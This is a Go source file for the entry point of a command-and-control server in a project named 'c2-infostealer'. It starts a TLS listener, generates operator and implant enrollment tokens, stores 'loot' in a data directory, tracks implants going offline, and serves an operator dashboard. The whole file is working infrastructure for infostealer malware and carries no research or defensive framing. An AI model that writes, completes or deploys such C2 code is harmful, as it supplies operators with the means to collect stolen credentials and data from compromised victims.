package main

import (
	"crypto/rand"
	"encoding/hex"
	"flag"
	"fmt"
	"log"
	"net/http"
	"os"
	"path/filepath"
	"time"

	"c2-infostealer/internal/server"
)

func main() {
	listen := flag.String("listen", "127.0.0.1:8443", "listen address")
	dataDir := flag.String("data", "data", "state/loot directory")
	webDir := flag.String("web", "web/dist", "dashboard bundle directory")
	certPath := flag.String("cert", "", "TLS cert (default <data>/cert.pem)")
	keyPath := flag.String("key", "", "TLS key (default <data>/key.pem)")
	admin := flag.String("token", "", "operator token (generated if empty)")
	noTLS := flag.Bool("no-tls", false, "serve plain HTTP (behind a proxy or for local dev)")
	enroll := flag.String("enroll", "", "implant enroll token (generated if empty)")
	flag.Parse()

	if *certPath == "" {
		*certPath = filepath.Join(*dataDir, "cert.pem")
	}
	if *keyPath == "" {
		*keyPath = filepath.Join(*dataDir, "key.pem")
	}
	if err := os.MkdirAll(*dataDir, 0o755); err != nil {
		log.Fatal(err)
	}
	if err := server.EnsureCert(*certPath, *keyPath); err != nil {
		log.Fatalf("tls: %v", err)
	}
	if *admin == "" {
		*admin = "adm_" + randHex(16)
	}
	if *enroll == "" {
		*enroll = "enr_" + randHex(16)
	}

	store, err := server.OpenStore(*dataDir)
	if err != nil {
		log.Fatal(err)
	}
	srv := server.New(store, *admin, *enroll, *webDir)

	go func() {
		for range time.Tick(5 * time.Second) {
			store.MarkOffline(time.Now().Unix())
		}
	}()

	httpSrv := &http.Server{
		Addr:              *listen,
		Handler:           srv.Handler(),
		ReadHeaderTimeout: 10 * time.Second,
	}
	scheme := "https"
	if *noTLS {
		scheme = "http"
	}
	fmt.Printf("c2 listening on %s://%s\noperator token: %s\nenroll token:   %s\n", scheme, *listen, *admin, *enroll)
	var errRun error
	if *noTLS {
		errRun = httpSrv.ListenAndServe()
	} else {
		errRun = httpSrv.ListenAndServeTLS(*certPath, *keyPath)
	}
	if errRun != nil {
		log.Fatal(errRun)
	}
}

func randHex(n int) string {
	b := make([]byte, n)
	if _, err := rand.Read(b); err != nil {
		panic(err)
	}
	return hex.EncodeToString(b)
}
